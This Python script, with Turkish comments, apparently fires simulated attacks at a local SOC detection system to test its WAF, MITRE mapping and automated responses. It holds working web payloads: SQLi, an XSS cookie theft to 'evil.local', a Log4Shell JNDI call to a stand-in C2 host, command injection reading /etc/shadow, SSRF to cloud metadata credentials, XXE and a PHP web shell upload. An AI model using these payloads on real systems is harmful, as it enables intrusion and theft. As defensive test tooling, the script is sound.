#!/usr/bin/env python3
"""
scripts/attack_test.py

Tek bir bilgisayar üzerinde (ikinci bir cihaza ihtiyaç duymadan) 14 farklı dış
saldırgan IP adresinden geliyormuş gibi gerçek TCP/HTTP siber saldırı senaryoları üretir.

Her senaryo kendi kaynak port aralığını (44000-48000) kullanır; `core/live_soc.py` bu
aralıkları farklı dış tehdit aktörü IP'lerine eşleyerek hem Katman 1/2 modellerini,
davranış motorunu, Qwen Threat Validator'ı, MITRE ATT&CK Mapper'ı hem de otonom
SOAR Action Agent'ı uçtan uca test eder:

  --- Web & Application Exploits (Initial Access / Execution) ---
  1) SQL Injection (SQLi)               [185.220.101.46] -> MITRE T1190     | WAF + IP Block
  2) Cross-Site Scripting (XSS)         [45.155.205.233] -> MITRE T1190     | WAF + IP Block
  3) Path Traversal / LFI               [91.240.118.172] -> MITRE T1190     | WAF + IP Block
  4) OS Command Injection (RCE)         [193.32.162.159] -> MITRE T1190     | WAF + IP Block
  8) SSRF & Cloud Metadata Exploit      [77.91.124.55]   -> MITRE T1190     | WAF + IP Block
  9) Server-Side Template Inj. (SSTI)   [94.156.177.21]  -> MITRE T1190     | WAF + IP Block
 11) Log4Shell (JNDI) + Exploit Scanner [45.142.212.100] -> MITRE T1190     | WAF + IP Block
 14) Privilege Escalation / JWT Bypass  [198.98.57.12]   -> MITRE T1078     | WAF + IP Block

  --- Credential Access & Discovery / Recon ---
  5) HTTP Credential Brute Force        [103.145.13.88]  -> MITRE T1110.001 | Rate Limit + IP Block
  6) API Parameter / IDOR Enumeration   [194.26.29.114]  -> MITRE T1595.002 | Rate Limit + IP Block
  7) Multi-Port TCP Service Scan        [162.142.125.10] -> MITRE T1046     | Rate Limit + IP Block
 10) Sensitive Dir/File Bruteforce      [178.128.90.44]  -> MITRE T1595.003 | Rate Limit + IP Block

  --- Impact (DoS) & Exfiltration ---
 12) HTTP Application-Layer DoS Flood   [141.98.11.77]   -> MITRE T1499     | Rate Limit + IP Block
 13) Data Exfiltration (Large Upload)   [91.132.147.205] -> MITRE T1041     | IP Block + Incident

Kullanım:
  python3 scripts/attack_test.py                   # Tüm 14 senaryoyu sırayla çalıştırır
  python3 scripts/attack_test.py 8 9 11 13         # Sadece seçilen senaryoları çalıştırır
  python3 scripts/attack_test.py --category web    # Kategori bazlı (web, recon, impact, exfil, auth)
  python3 scripts/attack_test.py --random 4        # Rastgele 4 farklı saldırı senaryosu çalıştırır
  python3 scripts/attack_test.py --list            # Tüm senaryoları ve kategorileri listeler
"""

import argparse
import http.client
import random
import socket
import time
import urllib.parse

TARGET_HOST = "127.0.0.1"
TARGET_PORT = 8765

# Port aralıkları core/live_soc.py içindeki SIMULATED_ATTACKER_RANGES ile birebir eşleşir
SCENARIO_PORT_RANGES = {
    1: (44000, 44299, "185.220.101.46"),
    2: (44300, 44599, "45.155.205.233"),
    3: (44600, 44899, "91.240.118.172"),
    4: (44900, 45199, "193.32.162.159"),
    5: (45200, 45499, "103.145.13.88"),
    6: (45500, 45749, "194.26.29.114"),
    7: (45750, 45999, "162.142.125.10"),
    8: (46000, 46299, "77.91.124.55"),
    9: (46300, 46599, "94.156.177.21"),
    10: (46600, 46899, "178.128.90.44"),
    11: (46900, 47199, "45.142.212.100"),
    12: (47200, 47499, "141.98.11.77"),
    13: (47500, 47799, "91.132.147.205"),
    14: (47800, 47999, "198.98.57.12"),
    22: (50100, 50399, "185.191.171.12"),
    23: (50400, 50699, "45.134.26.189"),
    24: (50700, 50999, "91.241.19.84"),
    25: (51000, 51299, "194.169.175.41"),
    26: (51300, 51599, "185.129.62.203"),
}

_port_cursors = {
    scen_id: random.randint(lo, hi - 50)
    for scen_id, (lo, hi, _) in SCENARIO_PORT_RANGES.items()
}


def _next_port(scenario_id: int) -> int:
    lo, hi, _ = SCENARIO_PORT_RANGES[scenario_id]
    cur = _port_cursors[scenario_id]
    nxt = cur + 1
    if nxt >= hi:
        nxt = lo
    _port_cursors[scenario_id] = nxt
    return cur


def send_simulated_http(
    scenario_id: int,
    method: str,
    path_and_query: str,
    body: str | None = None,
    extra_headers: dict | None = None,
    timeout: float = 3.0,
) -> int:
    headers = {
        "Host": f"{TARGET_HOST}:{TARGET_PORT}",
        "User-Agent": f"Mozilla/5.0 (X11; Linux x86_64) RedTeamSim/{scenario_id}.0",
        "Accept": "*/*",
        "Connection": "close",
    }
    if body is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    if extra_headers:
        headers.update(extra_headers)

    for _ in range(150):
        src_port = _next_port(scenario_id)
        conn = None
        try:
            conn = http.client.HTTPConnection(
                TARGET_HOST,
                TARGET_PORT,
                timeout=timeout,
                source_address=("127.0.0.1", src_port),
            )
            conn.request(
                method,
                path_and_query,
                body=body.encode("utf-8") if body is not None else None,
                headers=headers,
            )
            resp = conn.getresponse()
            resp.read(256)
            return resp.status
        except OSError as exc:
            if getattr(exc, "errno", None) in (48, 49, 98, 99):
                continue
            print(f"  [!] Bağlantı hatası ({path_and_query}): {exc}")
            return 0
        except Exception as exc:
            print(f"  [!] İstek hatası ({path_and_query}): {exc}")
            return 0
        finally:
            if conn is not None:
                try:
                    conn.close()
                except Exception:
                    pass
    return 0


# ==========================================================
# SENARYOLAR (1-14)
# ==========================================================

def scenario_1_sqli():
    ip = SCENARIO_PORT_RANGES[1][2]
    payload = "admin' UNION SELECT username,password FROM users--"
    path = "/login?user=" + urllib.parse.quote(payload)
    print(f"\n[Senaryo 1] SQL Injection (SQLi) | Saldırgan IP: {ip}")
    print(f"  -> İstek : GET {path}")
    status = send_simulated_http(1, "GET", path)
    print(f"  -> Yanıt : HTTP {status} | Beklenen: Layer-2 sql_injection + MITRE T1190 + WAF & IP Block")


def scenario_2_xss():
    ip = SCENARIO_PORT_RANGES[2][2]
    payload = "<script>fetch('http://evil.local/steal?c='+document.cookie)</script>"
    path = "/search?q=" + urllib.parse.quote(payload)
    print(f"\n[Senaryo 2] Cross-Site Scripting (XSS) | Saldırgan IP: {ip}")
    print(f"  -> İstek : GET /search?q={payload}")
    status = send_simulated_http(2, "GET", path)
    print(f"  -> Yanıt : HTTP {status} | Beklenen: Layer-2 xss + MITRE T1190 + WAF & IP Block")


def scenario_3_path_traversal():
    ip = SCENARIO_PORT_RANGES[3][2]
    payload = "../../../../etc/passwd"
    path = f"/download?file={payload}"
    print(f"\n[Senaryo 3] Path Traversal / LFI (/etc/passwd) | Saldırgan IP: {ip}")
    print(f"  -> İstek : GET {path}")
    status = send_simulated_http(3, "GET", path)
    print(f"  -> Yanıt : HTTP {status} | Beklenen: Layer-2 path_traversal + MITRE T1190 + WAF & IP Block")


def scenario_4_command_injection():
    ip = SCENARIO_PORT_RANGES[4][2]
    body = "host=127.0.0.1; cat /etc/shadow && whoami"
    path = "/api/diagnostics"
    print(f"\n[Senaryo 4] OS Command Injection (RCE) | Saldırgan IP: {ip}")
    print(f"  -> İstek : POST {path} | Body: {body}")
    status = send_simulated_http(4, "POST", path, body=body)
    print(f"  -> Yanıt : HTTP {status} | Beklenen: Layer-2 command_injection + MITRE T1190 + WAF & IP Block")


def scenario_5_credential_brute_force():
    ip = SCENARIO_PORT_RANGES[5][2]
    passwords = ["123456", "password", "admin123", "root2026", "qwerty", "letmein", "welcome1", "dragon"]
    print(f"\n[Senaryo 5] HTTP Credential Brute Force (8 Deneme) | Saldırgan IP: {ip}")
    print("  -> İstek : POST /api/login (user=admin, pass=123456..dragon)")
    unauthorized_count = 0
    for pwd in passwords:
        body = f"username=admin&password={pwd}"
        code = send_simulated_http(5, "POST", "/api/login", body=body)
        if code == 401:
            unauthorized_count += 1
        time.sleep(0.06)
    print(
        f"  -> Yanıt : {unauthorized_count}/{len(passwords)} adet HTTP 401 Unauthorized "
        "| Beklenen: http_credential_brute_force + MITRE T1110.001 + Rate Limit & IP Block"
    )


def scenario_6_parameter_enumeration():
    ip = SCENARIO_PORT_RANGES[6][2]
    print(f"\n[Senaryo 6] HTTP Parameter / IDOR Enumeration (id=1..15) | Saldırgan IP: {ip}")
    print("  -> İstek : GET /api/users?id=1..15")
    ok_count = 0
    for uid in range(1, 16):
        code = send_simulated_http(6, "GET", f"/api/users?id={uid}")
        if code > 0:
            ok_count += 1
        time.sleep(0.05)
    print(
        f"  -> Yanıt : {ok_count}/15 başarılı sorgu "
        "| Beklenen: http_parameter_enumeration + MITRE T1595.002 + Rate Limit & IP Block"
    )


def scenario_7_multi_port_scan():
    ip = SCENARIO_PORT_RANGES[7][2]
    scan_ports = [21, 22, 23, 25, 80, 445, 1433, 3306, 3389, 5432, 8765]
    print(f"\n[Senaryo 7] Multi-Port TCP Service Scan ({len(scan_ports)} Port) | Saldırgan IP: {ip}")
    print(f"  -> Taranan Portlar: {scan_ports}")
    open_ports = []
    closed_ports = []
    for dport in scan_ports:
        for _ in range(50):
            sport = _next_port(7)
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.4)
            try:
                s.bind(("127.0.0.1", sport))
                res = s.connect_ex((TARGET_HOST, dport))
                if res == 0:
                    open_ports.append(dport)
                    if dport == TARGET_PORT:
                        s.sendall(b"GET / HTTP/1.0\r\nHost: 127.0.0.1\r\n\r\n")
                else:
                    closed_ports.append(dport)
                break
            except OSError as exc:
                if getattr(exc, "errno", None) in (48, 49, 98, 99):
                    continue
                closed_ports.append(dport)
                break
            finally:
                try:
                    s.close()
                except Exception:
                    pass
        time.sleep(0.04)
    print(
        f"  -> Sonuç : Açık={open_ports}, Kapalı(RST)={closed_ports} "
        "| Beklenen: multi_port_service_scan + MITRE T1046 + Rate Limit & IP Block"
    )


def scenario_8_ssrf_cloud_metadata():
    ip = SCENARIO_PORT_RANGES[8][2]
    target_url = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
    path = "/api/proxy?url=" + urllib.parse.quote(target_url)
    print(f"\n[Senaryo 8] SSRF & Cloud Metadata İstismarı | Saldırgan IP: {ip}")
    print(f"  -> İstek : GET /api/proxy?url={target_url}")
    status = send_simulated_http(8, "GET", path)
    print(f"  -> Yanıt : HTTP {status} | Beklenen: Layer-2 ssrf + MITRE T1190 + WAF & IP Block")


def scenario_9_ssti_rce():
    ip = SCENARIO_PORT_RANGES[9][2]
    body = "template={{7*7}}${T(java.lang.Runtime).getRuntime().exec('id')}"
    path = "/api/render"
    print(f"\n[Senaryo 9] Server-Side Template Injection (SSTI RCE) | Saldırgan IP: {ip}")
    print(f"  -> İstek : POST {path} | Body: {body}")
    status = send_simulated_http(9, "POST", path, body=body)
    print(f"  -> Yanıt : HTTP {status} | Beklenen: Layer-2 ssti_rce + MITRE T1190 + WAF & IP Block")


def scenario_10_sensitive_dir_bruteforce():
    ip = SCENARIO_PORT_RANGES[10][2]
    probes = [
        "/.env",
        "/.git/config",
        "/backup.sql",
        "/phpinfo.php",
        "/actuator/env",
        "/admin/config.yml",
        "/wp-login.php",
        "/.DS_Store",
    ]
    print(f"\n[Senaryo 10] Hassas Dizin & Yedek Dosya Taraması ({len(probes)} Yol) | Saldırgan IP: {ip}")
    print(f"  -> İstekler: {', '.join(probes)}")
    codes = []
    for p in probes:
        codes.append(send_simulated_http(10, "GET", p))
        time.sleep(0.05)
    print(
        f"  -> Yanıt : HTTP {codes} "
        "| Beklenen: sensitive_directory_bruteforce + MITRE T1595.003 + Rate Limit & IP Block"
    )


def scenario_11_log4shell_jndi():
    ip = SCENARIO_PORT_RANGES[11][2]
    jndi_payload = "${jndi:ldap://evil.c2-server.net:1389/Basic/Command/Base64/d2hvYW1p}"
    path = "/api/version?v=" + urllib.parse.quote(jndi_payload)
    print(f"\n[Senaryo 11] Log4Shell (CVE-2021-44228 JNDI) + Exploit Scanner | Saldırgan IP: {ip}")
    print(f"  -> İstek : GET /api/version | User-Agent: Nuclei/3.2 {jndi_payload}")
    status = send_simulated_http(
        11,
        "GET",
        path,
        extra_headers={"User-Agent": f"Nuclei/3.2 {jndi_payload}"},
    )
    print(f"  -> Yanıt : HTTP {status} | Beklenen: Layer-2 jndi_exploit + MITRE T1190 + WAF & IP Block")


def scenario_12_http_app_dos_flood():
    ip = SCENARIO_PORT_RANGES[12][2]
    count = 18
    print(f"\n[Senaryo 12] HTTP Application-Layer DoS Flood ({count} Hızlı İstek) | Saldırgan IP: {ip}")
    print(f"  -> İstek : {count}x ardışık GET /search?q=heavy_wildcard_query")
    ok = 0
    for _ in range(count):
        code = send_simulated_http(12, "GET", "/search?q=heavy_wildcard_query")
        if code > 0:
            ok += 1
        time.sleep(0.015)
    print(
        f"  -> Yanıt : {ok}/{count} istek işlendi "
        "| Beklenen: http_application_flood + MITRE T1499 + Rate Limit & IP Block"
    )


def scenario_13_data_exfiltration_upload():
    ip = SCENARIO_PORT_RANGES[13][2]
    # ~18 KB simüle edilmiş hassas tablo dışa aktarımı
    fake_rows = "&".join(
        f"row_{i}=cust_{i}|email=user{i}@corp.local|hash=sha256_demo_{i:04d}"
        for i in range(180)
    )
    body = f"dump_filename=customers_secret_dump.csv&exfil_mode=bulk&{fake_rows}"
    path = "/api/exfil"
    print(f"\n[Senaryo 13] Veri Sızıntısı / Yetkisiz Büyük Dışa Aktarım | Saldırgan IP: {ip}")
    print(f"  -> İstek : POST {path} | Gövde Boyutu: {len(body):,} byte")
    status = send_simulated_http(13, "POST", path, body=body)
    print(
        f"  -> Yanıt : HTTP {status} "
        "| Beklenen: suspicious_data_exfiltration + MITRE T1041 + IP Block & Incident"
    )


def scenario_14_privilege_escalation_jwt():
    ip = SCENARIO_PORT_RANGES[14][2]
    # İmzasız (alg:none) sahte demo JWT başlığı + admin rolü yükseltme denemesi
    unsigned_jwt = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoic3VwZXJhZG1pbiJ9."
    body = f"username=guest&role=superadmin&is_admin=true&token={unsigned_jwt}"
    path = "/api/admin/grant"
    print(f"\n[Senaryo 14] Yetki Yükseltme (Privilege Escalation & JWT alg:none Bypass) | Saldırgan IP: {ip}")
    print(f"  -> İstek : POST {path} | Body: role=superadmin&is_admin=true&token=...")
    status = send_simulated_http(14, "POST", path, body=body)
    print(
        f"  -> Yanıt : HTTP {status} "
        "| Beklenen: Layer-2 privilege_escalation + MITRE T1078 + WAF & IP Block"
    )


def scenario_22_xxe():
    ip = SCENARIO_PORT_RANGES[22][2]
    body = '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><user>&xxe;</user>'
    print(f"\n[Senaryo 22] XML External Entity (XXE) Injection | Saldırgan IP: {ip}")
    status = send_simulated_http(22, "POST", "/api/diagnostics", body=body)
    print(f"  -> Yanıt : HTTP {status} | Beklenen: Layer-2 xxe + MITRE T1190")


def scenario_23_deserialization():
    ip = SCENARIO_PORT_RANGES[23][2]
    body = 'payload=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3Rvcg=='
    print(f"\n[Senaryo 23] Insecure Deserialization Gadget | Saldırgan IP: {ip}")
    status = send_simulated_http(23, "POST", "/api/diagnostics", body=body)
    print(f"  -> Yanıt : HTTP {status} | Beklenen: Layer-2 deserialization + MITRE T1190")


def scenario_24_webshell_c2():
    ip = SCENARIO_PORT_RANGES[24][2]
    print(f"\n[Senaryo 24] Web Shell C2 Backdoor Probe | Saldırgan IP: {ip}")
    status = send_simulated_http(24, "GET", "/uploads/c99.php?cmd=whoami")
    print(f"  -> Yanıt : HTTP {status} | Beklenen: Layer-2 webshell_c2 + MITRE T1505.003")


def scenario_25_malicious_file_upload():
    ip = SCENARIO_PORT_RANGES[25][2]
    body = 'Content-Disposition: form-data; name="file"; filename="backdoor.php"\r\n\r\n<?php system($_GET["c"]); ?>'
    print(f"\n[Senaryo 25] Malicious Executable File Upload | Saldırgan IP: {ip}")
    status = send_simulated_http(25, "POST", "/api/upload", body=body)
    print(f"  -> Yanıt : HTTP {status} | Beklenen: Layer-2 malicious_file_upload + MITRE T1190")


def scenario_26_api_graphql_abuse():
    ip = SCENARIO_PORT_RANGES[26][2]
    body = '{"query":"query IntrospectionQuery { __schema { types { name fields { name } } } }"}'
    print(f"\n[Senaryo 26] API / GraphQL Introspection & Mass-Assignment | Saldırgan IP: {ip}")
    status = send_simulated_http(26, "POST", "/api/diagnostics", body=body)
    print(f"  -> Yanıt : HTTP {status} | Beklenen: Layer-2 api_graphql_abuse + MITRE T1190")


SCENARIOS = {
    1: ("SQL Injection (SQLi)", "web", scenario_1_sqli),
    2: ("Cross-Site Scripting (XSS)", "web", scenario_2_xss),
    3: ("Path Traversal / LFI", "web", scenario_3_path_traversal),
    4: ("OS Command Injection (RCE)", "web", scenario_4_command_injection),
    5: ("HTTP Credential Brute Force", "auth", scenario_5_credential_brute_force),
    6: ("API Parameter / IDOR Enumeration", "recon", scenario_6_parameter_enumeration),
    7: ("Multi-Port TCP Service Scan", "recon", scenario_7_multi_port_scan),
    8: ("SSRF & Cloud Metadata Exploit", "web", scenario_8_ssrf_cloud_metadata),
    9: ("Server-Side Template Injection (SSTI)", "web", scenario_9_ssti_rce),
    10: ("Sensitive Dir/File Bruteforce", "recon", scenario_10_sensitive_dir_bruteforce),
    11: ("Log4Shell (JNDI) & Scanner Probe", "web", scenario_11_log4shell_jndi),
    12: ("HTTP Application-Layer DoS Flood", "impact", scenario_12_http_app_dos_flood),
    13: ("Data Exfiltration / Dump Upload", "exfil", scenario_13_data_exfiltration_upload),
    14: ("Privilege Escalation / JWT Bypass", "auth", scenario_14_privilege_escalation_jwt),
    22: ("XML External Entity (XXE)", "web", scenario_22_xxe),
    23: ("Insecure Deserialization", "web", scenario_23_deserialization),
    24: ("Web Shell C2 Backdoor", "web", scenario_24_webshell_c2),
    25: ("Malicious File Upload", "web", scenario_25_malicious_file_upload),
    26: ("API / GraphQL Abuse", "web", scenario_26_api_graphql_abuse),
}


def main():
    parser = argparse.ArgumentParser(
        description="MITRE SOC Çoklu Saldırı Simülatörü (14 Senaryo / 14 Farklı Dış IP)"
    )
    parser.add_argument("scenarios", nargs="*", type=int, help="Çalıştırılacak senaryo numaraları (örn: 1 8 11)")
    parser.add_argument("--list", action="store_true", help="Tüm senaryoları listeler")
    parser.add_argument(
        "--category",
        choices=["web", "auth", "recon", "impact", "exfil"],
        help="Belirli bir taktik kategorisindeki senaryoları çalıştırır",
    )
    parser.add_argument("--random", type=int, metavar="N", help="Rastgele N adet senaryo seçip çalıştırır")
    args = parser.parse_args()

    if args.list:
        print("Kullanılabilir Saldırı Senaryoları (14 Adet):")
        for sid, (title, cat, _) in SCENARIOS.items():
            ip = SCENARIO_PORT_RANGES[sid][2]
            print(f"  {sid:>2}) [{cat:<6}] {title:<38} (Saldırgan IP: {ip})")
        print("\nÖrnekler:")
        print("  python3 scripts/attack_test.py                  # Tüm 14 senaryoyu çalıştırır")
        print("  python3 scripts/attack_test.py 8 9 11 13        # Sadece seçili senaryolar")
        print("  python3 scripts/attack_test.py --category web   # Yalnızca web istismarları")
        print("  python3 scripts/attack_test.py --random 5       # Rastgele 5 saldırı senaryosu")
        return

    if args.scenarios:
        selected = [s for s in args.scenarios if s in SCENARIOS]
    elif args.category:
        selected = [sid for sid, (_, cat, _) in SCENARIOS.items() if cat == args.category]
    elif args.random:
        k = max(1, min(args.random, len(SCENARIOS)))
        selected = random.sample(list(SCENARIOS.keys()), k)
    else:
        selected = list(SCENARIOS.keys())

    print("=== MITRE SOC Çoklu Saldırı Simülatörü (14 Senaryo / 14 Farklı Dış IP) ===")
    print(f"Hedef SOC Sunucusu : {TARGET_HOST}:{TARGET_PORT}")
    print(f"Seçilen Senaryolar : {selected}")

    for idx, sid in enumerate(selected):
        _, _, fn = SCENARIOS[sid]
        fn()
        if idx + 1 < len(selected):
            time.sleep(0.8)

    print(
        "\n[+] Seçilen tüm saldırı senaryoları gönderildi! "
        "~10-12 saniye içinde live_soc.py ekranında ve Dashboard'da her saldırgan IP için "
        "farklı MITRE tekniklerini (T1190, T1110.001, T1595.002/003, T1046, T1499, T1041, T1078) ve SOAR aksiyonlarını görebilirsin."
    )


if __name__ == "__main__":
    main()
